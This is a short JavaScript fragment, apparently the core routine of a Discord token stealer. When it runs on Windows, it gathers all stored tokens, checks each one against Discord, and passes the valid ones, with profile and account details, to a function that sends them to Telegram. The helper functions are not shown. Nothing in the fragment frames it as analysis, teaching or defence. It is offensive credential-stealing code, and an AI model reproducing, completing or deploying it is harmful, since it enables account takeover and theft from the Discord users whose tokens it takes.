async function send(extractAllTokens, verifyDiscordToken, sendTokenToTelegram) {
  if (process.platform === 'win32') {
    const tokens = await extractAllTokens();
    for (const { token, profile } of tokens) {
      const tokenInfo = await verifyDiscordToken(token);
      if (tokenInfo.valid) await sendTokenToTelegram(token, profile, tokenInfo);
    }
  }
}
